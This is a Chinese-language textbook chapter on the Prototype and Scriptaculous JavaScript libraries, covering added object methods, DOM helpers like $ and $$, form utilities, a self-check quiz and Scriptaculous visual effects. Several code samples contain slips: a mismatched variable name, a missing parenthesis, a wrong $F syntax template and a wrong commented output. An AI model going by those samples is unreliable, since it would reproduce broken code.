Prototype 为 JavaScript 添加了许多有用的功能。Prototype 的主要功能如下：

- 为 `String`、`Array`、`Number` 和 `Object` 等常见对象添加额外方法。
- 对 DOM 的扩展。
- 对事件处理和事件驱动编程的改进。
- 跨浏览器兼容性修复。
- 更轻松的面向对象编程和类创建。
- Ajax 编程实用程序（我们将在下一章中看到）。

Prototype 库实现在一个大的 .js 文件中。就像任何其他 JavaScript 文件一样，你必须在网页中链接到 Prototype。但首先，你必须通过访问 Prototype 主页 http://prototypejs.org/ 将 Prototype 库下载到你自己的计算机或 Web 服务器上。假设你将 Prototype 库下载到名为 prototype.js 的文件，并将该文件保存在与网页相同的文件夹中，那么在页面中包含 Prototype 的代码将如示例 10.1 所示。

```
<script src="prototype.js" type="text/javascript"></script>
```

### 示例 10.1 链接到 Prototype 库

就这样！脚本加载到页面后，你就可以在代码中使用 Prototype 的功能了。我们将演示 Prototype 带来的许多酷炫功能，但 Prototype API 文档网站 http://www.prototypejs.org/api 上还有更多文档和示例。请务必查看！

### 10.1.2 语言改进

下表显示了 Prototype 添加到各种现有 JavaScript 对象的一些有用方法。例如，数字（整数和实数）在 JavaScript 中从技术上讲是对象，这些对象具有方法。Prototype 为数字添加了几种方法，其中许多与 Math 类中发现的方法相似。尽管其中一些方法与 Math 类中发现的方法等效，但一些用户更喜欢 Prototype 提供的缩写语法。将整数转换为十六进制颜色部分和填充字符串的其他方法也很方便。表 10.1 列出了有用的方法，示例 10.2 演示了它们的用法。

| 方法名 | 描述 |
| :--- | :--- |
| abs() | 返回绝对值 |
| ceil() | 返回向上舍入到最近整数的数字 |
| floor() | 返回向下舍入到最近整数的数字 |
| round() | 返回向上或向下舍入到最近整数的数字 |
| toColorPart() | 将数字作为 2 位十六进制字符串返回，例如 "7F" |
| toPaddedString(length) | 将数字转换为带前导 0 的字符串；除非指定基数，否则使用基数 10（十进制） |
| toPaddedString(length, base) | |

#### 表 10.1 Prototype 的 Number 方法

```
var n = -42.1;
var k = 167.25;
n = n.round();      // -42
n = n.abs();        // 42
k = k.ceil();       // 168
var c = k.toColorPart(); // "a8"
var s = n.toPaddedString(5); // "00042"
```

### 示例 10.2 使用 Prototype 的 Number 方法

Prototype 为数组对象添加了几种方法，如表 10.2 所示。示例 10.3 演示了这些方法中几种的用法。

```
var a = [1, 2, 3, 3, 4, 5, 5, 5, 5];
a = a.without(5); // [1, 2, 3, 3, 4]
a.reverse(); // [4, 3, 3, 2, 1]
var index = a.indexOf(3); // 1
a = a.uniq(); // [4, 3, 2, 1]
```

### 示例 10.3 使用 Prototype 的数组方法

| 方法名 | 描述 |
| :--- | :--- |
| clear() | 从数组中删除所有元素 |
| clone() | 返回数组的副本 |
| compact() | 返回数组的新版本，但不包含 null / undefined 值 |
| first() | 返回数组的第一个元素（如果数组为空则返回 undefined） |
| flatten() | 将多维数组转换为一维数组并返回 |
| indexOf(value) | 返回给定值第一次出现的索引，如果未找到则返回 -1 |
| inspect() | 表示数组的字符串，例如 "[10, 20, 30]" |
| intersect(array) | 返回一个新数组，包含两个数组中都存在的所有元素 |
| last() | 返回数组的最后一个元素（如果数组为空则返回 undefined） |
| lastIndexOf(value) | 返回给定值最后一次出现的索引，如果未找到则返回 -1 |
| reverse() | 将数组元素置于相反顺序；如果为可选参数 inline 传递 false，则返回此数组的副本 |
| uniq() | 返回一个与该数组相同但删除所有重复项的新数组 |
| without(value) | 返回一个与该数组相同但删除所有给定值出现项的新数组 |

Prototype 还为字符串添加了方法，其中许多列于表 10.3。示例 10.4 使用了其中几种方法。请注意，与 Number 方法一样，这些方法返回一个新的字符串对象值，而不是修改被调用的字符串。如果要修改现有字符串变量的值，必须重新赋值。

```
var s = " Jessica ";
s = s.times(3); // " Jessica Jessica Jessica "
s = s.strip(); // "Jessica Jessica Jessica"
if (s.endsWith("ica") && s.include("Jess")) {
    s = s.truncate(7); // "Jess..."
}
var a = s.toArray(); // ["J", "e", "s", "s", ".", ".", ".", "."]
```

### 示例 10.4 使用 Prototype 的字符串方法





| 方法名 | 描述 |
|---|---|
| blank() | 如果字符串为空或仅包含空白字符，则返回 true |
| camelize() | 将连字符字符串转换为驼峰字符串 |
| capitalize() | 将字符串的首字母大写，其余字母小写 |
| dasherize() | 将字符串中的所有下划线（'_'）转换为短横线（'-'） |
| empty() | 如果是空字符串，则返回 true |
| endsWith(string) | 如果该字符串以给定的字符串参数结尾，则返回 true |
| escapeHTML() | 将 HTML 特殊字符转换为其实体等价项 |
| evalJSON() | 以 JSON 格式求值字符串并返回解析后的对象 |
| evalScripts() | 将包含 <script> 标签的字符串作为 JavaScript 代码求值 |
| include(string) | 如果该字符串包含给定的字符串参数，则返回 true |
| isJSON() | 返回该字符串是否表示有效的 JSON 格式数据 |
| startsWith(string) | 如果该字符串以给定的字符串参数开头，则返回 true |
| strip() | 移除字符串开头和结尾的所有空白字符 |
| stripTags() | 移除字符串中的所有 HTML 标签 |
| times(count) | 将字符串连接 count 次 |
| toArray() | 将该字符串的字符作为数组返回 |
| toQueryParams() toQueryParams(sep) | 解析类 URI 的查询字符串，并返回由参数/值对组成的对象，由 & 或 sep 的值分隔 |
| truncate(length) truncate(length, suffix) | 将该字符串限制在给定长度；如果字符数超过给定长度，则追加 "..." 或 suffix 的值 |
| underscore() | 将驼峰字符串转换为由下划线（"_"）分隔的一系列单词 |
| unescapeHTML() | 移除标签并将 HTML 字符的实体转换为其普通形式 |

Prototype 还提供了一组可用于任何对象的方法。这些方法并未实际添加到每个 JavaScript 对象中，但可以通过编写单词 Object，后跟一个点和方法名，并将感兴趣的对象作为参数传递来在外部调用。特别有用的是 isType 方法，它们提供了一种简单的方式来测试对象的类型。不使用 Prototype 也可以通过 typeOf 函数完成此操作，但 typeOf 行为古怪且并非总是可靠。例如，它报告数组的类型为 "object" 而非更具体的类型（如 "array"），并且报告 null 的类型也是 "object"，这很危险且具有误导性。你也可以分别使用 keys 和 values 方法来获取对象的属性名和值列表。表 10.4 列出了有用的方法，示例 10.5 使用了它们。

| 方法名 | 描述 |
|---|---|
| Object.clone(obj) | 返回对象的浅拷贝 |
| Object.extend(obj) | 将 Prototype 的功能添加到对象中 |
| Object.inspect(obj) | 返回表示该对象的调试字符串 |
| Object.isArray(obj) | 如果对象是数组，则返回 true |
| Object.isElement(obj) | 如果对象是 DOM 元素，则返回 true |
| Object.isFunction(obj) | 如果对象是函数，则返回 true |
| Object.isHash(obj) | 如果对象是关联数组，则返回 true |
| Object.isNumber(obj) | 如果对象是数字，则返回 true |
| Object.isString(obj) | 如果对象是字符串，则返回 true |
| Object.keys(obj) | 返回该对象的所有属性/方法名组成的数组 |
| Object.toQueryString(obj) | 将对象的属性转换为返回的名称/值对字符串，例如 "action=ship&orderid=123" |
| Object.values(obj) | 返回该对象中所有属性值组成的数组 |

表 10.4 Prototype 的 Object 方法

```
var a = [10, 20, 30];
if (Object.isArray(a)) { // true
  var a2 = Object.clone(a); // [10, 20, 30]
}
if (Object.isNumber(a2[0])) { // true
  var keys = Object.keys(a2[0]); // ["abs", "ceil", "floor", ...]
}
```

示例 10.5 使用 Prototype 的 Object 方法

## 10.1.3 Prototype 和 DOM

Prototype 的许多更有趣的功能旨在使 JavaScript 的 HTML 文档对象模型（DOM）更易于使用。在本节中，我们将探讨其中几个功能。

### $ 函数

Prototype 提供了方便的 $ 函数，它是 document.getElementById 的简写。你可能已经注意到，我们大量使用 getElementById 来获取页面上各种 HTML 元素的 DOM 对象。由于这个名称太长，难以输入，Prototype 提供了同一功能的更短版本，其名称仅为一个字符：美元符号 $。这可能看起来很奇怪，但函数的名称就是 $，它接受一个字符串 id 作为参数，并返回与 document.getElementById 相同的结果。$ 函数的语法如示例 10.6 所示。

```
$("id")
```

示例 10.6 Prototype 的 $ 函数（通过 ID 获取 DOM 元素）

$ 可能看起来像是一个无用的函数，因为我们已经可以使用 document.getElementById 做同样的事情。但请相信我们：少打字是好事。一旦用上 $，就再也回不去了。例如，如果你的页面有一个 id 为 welcome 的段落，并且你想将其文本更改为 "Thanks for visiting!"，以前你会写：

```
var paragraph = document.getElementById("welcome"); // old and busted
paragraph.innerHTML = "Thanks for visiting!";
```

使用 Prototype，你可以改为编写以下内容：

```
$("welcome").innerHTML = "Thanks for visiting!"; // new hotness
```

示例 10.7 显示了前一章 DOM 示例的一个重构版本，该示例增加了元素的字体大小。使用 $ 使代码更短、更清晰。

```
// Called when one of the font radio buttons is clicked.
function fontClick() {
 $("lyrics").style.fontFamily = this.id;
 var oldsize = parseInt($("lyrics").style.fontSize) || 12;
 $("lyrics").style.fontSize = (oldSize + 2) + "pt";
}
```

示例 10.7 改进的 DOM 字体操作代码

### 扩展的 DOM 元素

Prototype 还向每个 DOM 元素对象添加了几十个新方法，因此使用 $ 函数检索的对象更强大且更易于使用。如果使用 $ 函数访问 DOM 元素，这些方法会自动可用。要在使用传统 getElementById 方法检索的元素上使用这些方法，你必须要么使用 Prototype 的 extend 方法，要么将元素作为第一个参数传递给该方法。

表 10.5 列出了其中许多方法。这些方法按其提供的功能类型分组。有很多新方法可供选择；初次查看列表时，你可能会感到不知所措。但你不需要全部使用它们。我们将指出其中几个我们认为最有用的方法。

当你有一个很长的页面，并希望浏览器向上或向下滚动，直到某个特定元素在视图中时，scrollTo 方法很有用：

```
if $("mycheckbox").checked) {
 $("orderform").scrollTo(); // scroll until order form is in view
}
```

有些方法旨在使操作 DOM 节点结构和遍历 DOM 树更加容易。remove 方法使从页面中移除元素更加容易。例如，以下代码（如果作为按钮的 onclick 处理程序附加）会导致按钮移除自身：

```
function buttonClick() {
 this.remove(); // remove the button that was clicked from the page
}
```

hide 和 show 方法在响应事件时，用于使元素在页面上消失或重新出现。identify 方法适用于为最初可能没有 id 的元素分配 id 值，例如使用 document.createElement 创建的元素。

有些方法可能看起来是多余的，例如 setOpacity，它设置元素的不透明度样式。为什么不直接通过引用 element.style.opacity 自己做呢？这些方法存在的原因是为了绕过各种浏览器不兼容问题。

Prototype 的大多数 DOM 方法，如果不返回其他值，实际上会返回调用它们的元素对象。这允许你链式调用，例如：

```
$("mytextdiv").cleanWhitespace().show().scrollTo();
```

本章的参考资料部分链接到 Prototype 官方网站上的一个名为 "How Prototype Extends the DOM" 的页面，描述了如何在 DOM 代码中使用其中许多扩展。

| 方法名 | 描述 |
|---|---|
| | **位置/大小** |
| absolutize(), relativize() | 将对象更改为绝对定位或相对定位 |
| cumulativeOffset(), cumulativeScrollOffset(), positionedOffset(), viewportOffset() | 分别返回包含该元素相对于页面最顶部/左侧角落、其包含的滚动容器、其最近的定位祖先或其页面可见部分的 x/y 偏移量的 2 元素数组 |
| getHeight(), getWidth() | 返回元素的计算高度或宽度 |
| scrollTo() | 将页面滚动，直到该元素出现在窗口顶部 |
| | **可见性** |
| hide(), show() | 使元素不可见（将 display 设置为 none）或可见 |
| toggle() | 在元素可见和不可见之间切换 |
| visible() | 如果元素当前可见，则返回 true |
| setOpacity(value) | 将元素的不透明度设置为 value（0.0-1.0 之间） |
| | **关于元素的信息** |
| empty() | 如果元素仅包含空白字符，则返回 true |
| identify() | 返回元素的 id，如果未找到 id，则为其分配一个唯一的 id |
| inspect() | 返回元素状态的字符串（调试时很有用） |
| match(selector) | 如果给定的 CSS 选择器匹配该元素，则返回 true |
| | **修改元素** |
| cleanWhitespace() | 移除该元素仅包含空白字符的子元素 |
| remove() | 从页面中移除元素 |
| replace(html) | 使用给定的文本或 HTML 代码替换元素 |
| update(content) | 将元素的内部 HTML 内容设置为给定值（本质上与设置元素的 innerHTML 相同） |

表 10.5 Prototype 的 DOM 对象方法





表 10.6 Prototype 的 DOM 样式方法

| 方法名 | 描述 |
| :--- | :--- |
| getStyle(name) | 返回给定 CSS 属性名的元素样式 |
| setStyle(styles) | 使用给定的名称/值对对象设置元素各种 CSS 属性名的样式 |

在上一章中，我们了解到可以使用 DOM 元素对象的 style 属性来为其设置样式。然而，我们也看到（在我们的 Rick Astley 字体更改示例中）style 属性不适用于读取元素上的现有样式。只有当样式在 HTML 中内联声明时（我们不推荐这样做）或之前通过 JavaScript DOM 代码设置时，它才能读取现有样式。

那么，如何获取元素上现有样式的信息呢？有方法可以做到这一点，但它们特定于特定的浏览器。Firefox、Opera 和 Safari 有一个名为 document.getComputedStyle 的方法可以帮助做到这一点。Internet Explorer 则为 DOM 元素提供了一个 currentStyle 属性，其行为类似。编写一个能与这两者及其各种不兼容性良好协作的脚本是一件麻烦事。

Prototype 登场了。Prototype 通过为每个 DOM 元素对象提供一个 getStyle 方法来对其进行扩展，如表 10.6 所示。该方法接受一个字符串参数，表示感兴趣的样式属性名称，并返回该属性的当前值。属性名可以是带连字符的，如 "font-size"，也可以是驼峰命名的，如 "fontSize"。（还有一个 setStyle 方法，但对于我们的目的来说，它不太有用。我们可以直接使用元素的 style 对象来设置样式。）

使用这个新方法，为我们旧的 Rick Astley 文本设置字体的代码可以写得更正确、更简单。我们不再需要使用默认字体大小 12；现在可以直接获取现有大小并加 2。示例 10.8 展示了改进后的代码。

```
// Called when one of the font radio button is clicked.
function fontClick() {
$("lyrics").style.fontFamily = this.id;
var oldSize = parseFloat($("lyrics").getStyle("font-size"));
$("lyrics").style.fontSize = (oldSize + 2) + "px";
}
```

示例 10.8 将字体大小放大 2px 的改进代码

虽然 getStyle 和 setStyle 使使用 CSS 属性名手动调整样式属性变得更容易，但更普遍地，我们希望通过向元素添加和删除 CSS 类名来实践不显眼的样式设置。我们在上一章中看到，DOM 元素对象有一个 className 属性，我们可以使用它来实现不显眼的样式设置。但它有其缺点。值得注意的是，它的值只是一个字符串。这使得查找给定类是否包含在 className 的字符串值中变得很丑陋，而从包含 4 或 5 个我们想要保留的其他类的 className 值中删除单个类则更丑陋。HTML5 添加了新的 classList 属性来管理类，但旧版浏览器不支持它。

幸运的是，Prototype 还包含帮助我们管理附加到 DOM 元素的类名的功能。表 10.7 列出了 Prototype 添加到每个 DOM 元素对象的几种用于设置 CSS 类的方法。

表 10.7 Prototype 的 DOM 元素 CSS 类方法

| 方法名 | 描述 |
|---|---|
| addClassName(name) | 将给定的 CSS 类添加到此元素的类集合中 |
| classNames() | 返回应用于此元素的 CSS 类列表 |
| hasClassName(name) | 如果给定的 CSS 类已应用于此元素，则返回 true |
| removeClassName(name) | 从此元素的类集合中删除给定的类属性 |
| toggleClassName(name) | 如果不存在给定类，则添加它；否则将其删除 |

在上一章中，我们编写了一个带有可搜索文本的程序，它会高亮显示包含给定搜索短语的每个段落。该程序的代码可以通过调用 addClassName 和 removeClassName 来使用 Prototype 进行改进，以管理应用于段落的类。这样，如果任何段落有其他现有类附加到它们上，那些类就不会被我们的 DOM 代码丢失。新代码如示例 10.9 所示。

```
// Called when the Search button is clicked.
// Looks for paragraphs matching a search string and highlights them.
function searchClick() {
    var main = document.getElementById("main");
    var mainParas = main.getElementsByTagName("p");

    for (var i = 0; i < mainParas.length; i++) {
        if (mainParas[i].innerHTML.indexOf($("searchtext").value) >= 0) {
            mainParas[i].addClassName("highlighted");
        } else {
            mainParas[i].removeClassName("highlighted");
        }
    }
}
```

示例 10.9 使用 Prototype 设置 CSS 类

## 10.1.5 遍历 DOM

Prototype 为 DOM 元素节点提供了几个额外的方法，让我们可以更轻松地遍历 DOM 树并访问元素的祖先、兄弟和子节点。Prototype 提供的最重要的好处之一是，它的方法仅处理元素节点，不会有文本或属性节点干扰。另一个很好的好处是，Prototype 让我们能够比标准 DOM 更深入地向上或向下遍历树。我们不仅可以查看节点的父节点，还可以请求其所有祖先，即树中位于此节点之上的节点：父母、祖父母等等。同样，我们不仅可以查看节点的直接子节点，还可以请求其所有后代，即树中位于此节点之下的节点：子节点、孙子节点等等。我们甚至可以进行过滤，只请求匹配某些条件的祖先/兄弟/后代。表 10.8 列出了相关方法。图 10.1 显示了方法与当前 DOM 元素的关系。

![](img/b9238616310716971170a44e5b96fc70_406_0.png)

图 10.1 元素及其相邻节点

| 方法名 | 描述 |
|---|---|
| ancestors() | 返回对象在 DOM 树中的祖先数组：父母、祖父母等 |
| siblings() | 返回此元素的所有兄弟元素的数组（仅元素） |
| previousSiblings(), nextSiblings() | 返回此元素之前或之后的所有兄弟元素的数组 |
| previous(), previous(selector) next(), next(selector) | 返回此元素之前或之后的兄弟元素（仅元素），可选地匹配给定的 CSS 选择器；如果未找到前一个或后一个兄弟元素，则返回 undefined |
| adjacent(selector) | 返回此元素匹配给定 CSS 选择器的所有兄弟元素的数组 |
| childElements() | 返回此元素的子元素数组（仅元素） |
| descendantOf(element) | 如果此元素是页面 DOM 树中 element 的子元素、孙子元素等，则返回 true |
| descendants() | 返回对象的子元素、孙子元素等的数组 |
| down(selector) down(selector, index) | 返回匹配给定可选 CSS 选择器的元素的第一个（或第 n 个）后代；如果未给出选择器，则考虑所有后代 |
| up(selector) up(selector, index) | 返回匹配给定可选 CSS 选择器的元素的第一个（或第 n 个）祖先；如果未给出选择器，则考虑所有祖先 |

例如，如果页面上有一个 id 为 main 的元素，并且你想将其邻居的文本更改为以感叹号结尾，你可以编写示例 10.10 中的代码。

```
var siblings = $("main").siblings();
for (var i = 0; i < siblings.length; i++) {
    siblings[i].innerHTML += "!";
}
```

示例 10.10 使用 Prototype 的 DOM 节点方法处理兄弟元素

请注意，siblings 与 Prototype 的其他 DOM 扩展一样，是一个方法，必须带括号调用，不同于内置的 DOM 属性 firstChild、nextSibling 等。

## 选择节点组

在 DOM 章节中，我们了解到 document.getElementsByTagName 和 document.querySelectorAll 方法，可以使用给定的 HTML 标签获取 DOM 元素数组。这些方法对于遍历许多元素并处理它们很有用。我们在 DOM 章节的可搜索粉丝网站示例中使用了这种技术。（你可能希望快速回顾该部分。）

旧版浏览器不支持 querySelector 或 querySelectorAll 方法，这使得通过 CSS 选择器字符串选择节点组变得困难得多。但 Prototype 来解救我们了。Prototype 向 document 对象（以及所有其他 DOM 对象）添加了一些方法，用于访问节点组。其中最有用的方法列于表 10.9。

全局 $$ 函数本质上等同于 document.querySelectorAll，查找并返回匹配给定 CSS 选择器的所有元素的数组。（我们与学生开玩笑地将 $$ 称为“mo' money”函数。）$$ 的一个好处是它可以在任何浏览器中工作。另一个好处是 $$ 比冗长的 document.querySelectorAll 更容易输入。querySelectorAll 方法被添加到 DOM 中，是因为 Prototype 和 jQuery 等库的影响，它们起源了基于类 CSS 选择器搜索 DOM 节点的想法。

| 方法名 | 描述 |
| :--- | :--- |
| $$(selector) | 返回匹配给定 CSS 选择器字符串的所有 DOM 元素的数组，例如 "div#sidebar > li" |
| element.select(selector) | 类似于 $$，但仅在给定的父元素内搜索 |

表 10.9 Prototype 的 DOM 选择方法

示例 10.11 演示了使用 $$ 隐藏 id 为 news 的 div 中包含的所有 announcement 类的段落。

```
var paragraphs = $$("div#news p.announcement");
for (var i = 0; i < paragraphs.length; i++) {
    paragraphs[i].hide();
}
```

示例 10.11 使用 Prototype 的 $$ 函数

$$ 返回的结果在技术上不是数组，而是一个类数组对象，通常可以像数组一样使用。这个对象与真实数组的一个区别是，它有一个名为 each 的额外方法，该方法接受一个函数作为参数，并为集合中的每个 DOM 元素调用一次该函数。你传递的函数应将 DOM 元素作为其参数。这导致了一种常见的“调用链”惯用法，即调用 $$ 然后立即在结果上调用 each。示例 10.12 演示了这种技术。





$$("div#news p.announcement").each(function(p) { p.hide(); });

### 示例 10.12 使用 each 函数

你可以进一步运用 each 惯用法。如果你想要应用于搜索中每个 DOM 元素的函数，仅仅是调用该元素自身的某个无参数方法（例如 hide、show、scrollTo 等），那么你可以直接将相应的方法本身作为函数参数传递给 each。这些方法存储在 Prototype 的 Element 对象中，因此你可以使用 Element.scrollTo 或 Element.show 这样的名称来引用它们。示例 10.13 演示了这一巧妙技术；该代码的行为与前一个示例相同。

$$("div#news p.announcement").each(Element.hide);

### 示例 10.13 将 each 与 Element 方法一起使用

虽然 each 很有用，但这本教材的作者通常更倾向于采用经典方法：获取结果并使用 for 循环遍历，因为对于许多不熟悉 Prototype 库特性的学生或程序员来说，这种代码更易于理解。

$$ 也可以在 window.onload 处理程序中使用，以将事件处理程序附加到一组元素。例如，示例 10.14 中的代码监听 id 为 game 的 section 内部所有带有 control 类的按钮的点击事件。

```
window.onload = function() {
    var gameButtons = $$("#game > button.control");
    for (var i = 0; i < gameButtons.length; i++) {
        gameButtons[i].onclick = gameButtonClick;
    }
}
function gameButtonClick() {
    ...
}
```

### 示例 10.14 使用 $$ 附加事件处理程序

Prototype 还在 document 和其他每个 DOM 对象中提供了 select 方法。这允许你执行与 $$ 等效的操作，但只针对页面的一部分。我们不常使用 select，因为 $$ 非常通用且强大。

## 10.1.6 Prototype 与表单

Prototype 包含几个用于处理 HTML 表单的有用功能。由于常见的 JavaScript 使用模式是获取表单控件的 DOM 对象，然后检查或设置其值，Prototype 还包含一个名为 $F 的 $ 变体。$F 函数接受表单控件的 id 字符串作为参数，并返回该控件的值。例如，对于输入文本控件，$F 返回输入到该文本框中的文本。示例 10.15 显示了 $F 函数的语法。

```
var name = $("f" + id);
```

### 示例 10.15 访问表单控件值的语法模板

$F 不提供通过其他方式（例如 $ 函数和 value 属性）无法实现的任何功能，但它是获取表单控件值的一种简洁方式。

Prototype 还为每个表单控件添加了一组额外的方法，这些方法用于操作控件及其值很有用。表 10.10 显示了几个有用的方法。例如，如果表单中有一个 id 为 tip 的文本框，并且你想在该文本框表示小于 10 的整数时清除其文本，可以编写如下代码：

```
if ($F("tip") < 10) {
 $("tip").clear(); // erase text if number typed is too small
}
```

| 方法名 | 描述 |
| :--- | :--- |
| activate() | 使控件获得焦点并选中其文本（如果有） |
| clear() | 从控件中删除任何文本 |
| disable(), enable() | 禁用或启用表单控件值的更改 |
| focus() | 使控件获得焦点 |
| getValue() | 返回控件的当前值（通常是字符串，但对于多选列表框是字符串数组）；$F 的长形式 |
| present() | 如果控件中有任何输入文本，则返回 true |
| select() | 选中/高亮控件中的文本 |
| setValue(value) | 将控件的当前值设置为给定值 |

表 10.10 Prototype 表单控件元素方法

### 自检

- 1. 以下代码运行后，下列数组的内容是什么？
  ```javascript
  var nums = [2.7, 5.1, 18.6, 5.1, 2.7, 16, 27];
  nums = nums.uniq().without(16);
  for (var i = 0; i < nums.length; i++) {
    nums[i] = nums[i].round();
    if (nums[i] % 2 == 0) {
      nums[i] = nums[i].toColorPart().times(3);
    }
  }
  ```
- 2. 假设我们有一个 id 为 box 的元素。我们如何使用 Prototype 使该元素在页面上不可见？我们如何从页面中删除该元素？
- 3. 假设我们有一个 id 为 box 的元素。我们如何使用 Prototype 检查该元素的字体是否为粗体，如果是，则还将字体设为斜体？
- 4. 在 Prototype 的术语中，父节点和祖先节点有什么区别？子节点和后代节点有什么区别？
- 5. 你如何使用 Prototype 检索页面中 id 为 container 的 div 内部所有带有 CSS 类 story 的段落（p）元素的 DOM 对象？

## 10.2 Scriptaculous

为网站添加精致效果可能看起来需要大量工作，但收益相对较小。假设你正在编写一个简单的 Web 应用程序来维护用户的杂货清单。当用户向列表添加项目时，你希望该项目逐渐淡入，而不是立即出现。你还希望允许用户通过将每个项目拖动到新位置来重新组织列表，并通过双击列表项来编辑列表项。这些小改进需要大量代码和测试才能正确运行，这会占用编写应用程序核心功能的时间。

幸运的是，有几个免费的 JavaScript 库专门用于视觉效果和其他 UI 增强。在本节中，我们将使用一个名为 Scriptaculous 的库来增强 Web 应用程序的外观和可用性。

Scriptaculous 是基于 Prototype 库构建的，可用于以下目的：

- 视觉效果（动画、淡入/淡出、高亮显示等）
- 拖放行为
- Ajax 小部件
  - 自动完成文本字段（类似于 Google Suggest 的预测下拉列表）
  - 原位编辑器（可单击、可编辑并可发送到服务器的文本）
- DOM 构建器和其他增强
- 单元测试和其他实用程序

在本文中，我们不会介绍 Scriptaculous 的 DOM 构建器或测试实用程序，但有关这些主题的文档列在本章的参考文献中。

### 使用 Scriptaculous

要使用 Scriptaculous 库，必须从 Scriptaculous 网站下载并链接该库，就像我们使用 Prototype 时所做的那样。由于 Scriptaculous 是基于 Prototype 库构建的，因此必须在 Scriptaculous 库之前将 Prototype 库链接到页面。最后是你自己的 .js 文件，它依赖于这两个库。示例 10.16 显示了如何链接一个名为 myscript.js 的 JavaScript 文件，该文件使用 Scriptaculous 库。

```
<script src="prototype.js" type="text/javascript"></script>
<script src="scriptaculous.js" type="text/javascript"></script>
<script src="myscript.js" type="text/javascript"></script>
```

### 示例 10.16 链接到 Scriptaculous

还值得一提的是，Scriptaculous 是一个相对较新的库，因此不如 Prototype 库稳健。有时你可能会发现 Scriptaculous 的某些部分有 bug，或者遇到一些奇怪的行为。更糟糕的是，Scriptaculous 的 API 不完整，因此一些功能完全没有文档。尽管如此，Scriptaculous 是一个易于使用的库，可以为网站提供许多出色的功能。

### 10.2.1 视觉效果

Scriptaculous 为块级元素提供了多种易于使用的动画效果。要在元素上使用效果，请在元素上调用效果对应的方法。向元素添加效果的语法如下：

```
$(element or id).effectName();
```

### 示例 10.17 启动 Scriptaculous 效果的语法模板

示例 10.18 在点击 doughboy 时使其左右抖动。请注意，shake() 方法调用必须在 div 上，而不是在 img 上，因为 img 不是块级元素。当元素有指示高度和宽度的 CSS 样式时，效果效果最好；默认情况下，块元素的宽度是页面长度，如果效果生效时动画超出屏幕，可能会出现水平滚动条。

```
<h1>Tickle the Doughboy!</h1>
<div id="doughboy">
  <img src="doughboy.jpg" alt="dough boy" />
</div>

window.onload = function() {
  $("doughboy").onclick = tickle;
};

function tickle() {
  $("doughboy").shake();
}
```

### 示例 10.18 一个 Scriptaculous 效果

请注意，该对象是通过 Prototype 的 $ 函数引用的。Prototype 的 $ 函数不仅仅是 document.getElementById 的快捷方式。通过调用 $，你还在对象上扩展了普通 JavaScript 对象不存在的额外功能，这使你可以直接在元素上调用 Scriptaculous 方法。在某些浏览器（例如 Firefox）中，Prototype 能够将方法添加到原生 JavaScript 语言，因此你不必使用 $。但是，某些浏览器（即 Internet Explorer）不允许外部文件扩展 JavaScript 的原生对象。因此，为了确保你的方法调用在所有浏览器中都能工作，你应始终通过 $（或 $$）获取元素。

```
// this code always works
var boy = $("doughboy");
boy.shake();

// this code always works
var items = $$("img");
for(var i = 0; i < items.length; i++) {
  items[i].shake();
}

// this code does NOT always work
var girl = document.getElementById("doughgirl");
girl.shake();
```

### 示例 10.19 $ 和 $$ 与 getElementById 在效果中的对比

Scriptaculous 视觉效果分为三大类：显示、隐藏和吸引注意力。“显示”方法会在元素之前设置为 display 时使其可见：



无。许多最常见的效果都列在下表中，不过我们鼓励你查看 Scriptaculous 演示页面上的动画，以观察效果的实际表现。

| Method Name | Behavior |
| :--- | :--- |
| appear() | 使元素淡入 |
| blindDown() | 元素“向下卷动” |
| grow() | 从中心生长 |
| slideDown() | 从底部滑入 |

Table 10.11 Scriptaculous 入场效果

| Method Name | Behavior |
| :--- | :--- |
| blindUp() | 从底部卷起 |
| dropOut() | 从页面掉落 |
| fade() | 使元素淡出 |
| fold() | 元素卷起，然后向左收缩 |
| puff() | 元素从页面扩展开去 |
| shrink() | 收缩到中心 |
| slideUp() | 从顶部先卷起 |
| squish() | 收缩到左上角 |
| switchOff() | 闪烁后收缩到中间 |

Table 10.12 Scriptaculous 退出效果

| Method Name | Behavior |
| :--- | :--- |
| pulsate() | 闪烁 |
| shake() | 来回摇晃 |

Table 10.13 Scriptaculous 注意力效果

处理使元素显现的可见效果时，有一个令人恼火的怪癖。在示例 10.20 中，有一个笑话和一个笑点。我们不想立即显示笑点，而是希望当你点击按钮时，答案能“淡入”。我们最初通过在 CSS 中将 punchline 元素设置为 display: none 来隐藏笑点，因为我们不希望在点击按钮之前就显示笑话的笑点，如示例 10.20 所示。

## 常见错误

未在元素上正确设置 display

```
<p>
What do you get if you cross an apple with a Christmas tree?
<button id="answerbutton">Show</button>
</p>
<p id="punchline">
A pineapple!
</p>
#punchline {
  display: none;
}
window.onload = function() {
  $("answerbutton").onclick = showPunchline;
};
function showPunchline() {
  $("punchline").appear();
}
```

## 示例 10.20 隐藏元素和效果中的常见错误

不过，如果你尝试运行那段代码，笑点将不会出现。问题在于，Scriptaculous 要求你将 display: none 设置为元素的内联样式属性，像 Appear 这样的效果才能生效；在 CSS 样式表中设置 display 属性将不起作用。示例 10.21 显示了修正后的 HTML。你也可以完全从 HTML 中省略 punchline 元素，并使用 JavaScript 创建并将元素附加到 DOM；虽然这可以避免内联样式，但如果需要隐藏的元素很多，这可能会变得麻烦。

```
<p>
What do you get if you cross an apple with a Christmas tree?
<button id="answer_button">Show</button>
</p>
<p id="punchline" style="display: none;">
A pineapple!
</p>
```

## 示例 10.21 修正后的隐藏元素代码

为对象添加视觉效果的另一种方法是构建一个 Effect 对象，并传递对元素的引用或元素的 id：

```
new Effect.name(element or id);
```

## 示例 10.22 备用效果语法的语法模板

调用视觉效果的这种语法与前面描述的方法调用所做的事情相同；事实上，每个方法调用实际上都是上述代码的快捷方式。不过，使用这种语法来构建 Effect 对象以触发视觉效果有些不直观，因为视觉效果是一种行为，而在计算机编程中，行为通常表示为方法调用。因为我们觉得方法调用语法更清楚地显示了程序员的意图，所以我们将在文本中使用这种语法。

前面表格中的视觉效果实际上都由六个核心效果组成：Effect.Highlight、Effect.Morph、Effect.Move、Effect.Opacity、Effect.Scale 和 Effect.Parallel。这些效果没有快捷方法，只能通过构建 Effect 对象来调用。

## 效果选项和事件

视觉效果的默认设置可能无法完美满足你的需求。可以通过将额外选项作为参数传递给方法调用来自定义效果。示例 10.23 显示了语法：

```
$(element or id).name(
  {
    option: value,
    ...
    option: value
  }
);
```

## 示例 10.23 向效果传递选项的语法模板

这里可以看到，该方法将一个存储选项/值对集合的匿名对象作为参数，这种惯用法最初在 Ajax 章节的 Ajax.Request 中出现。

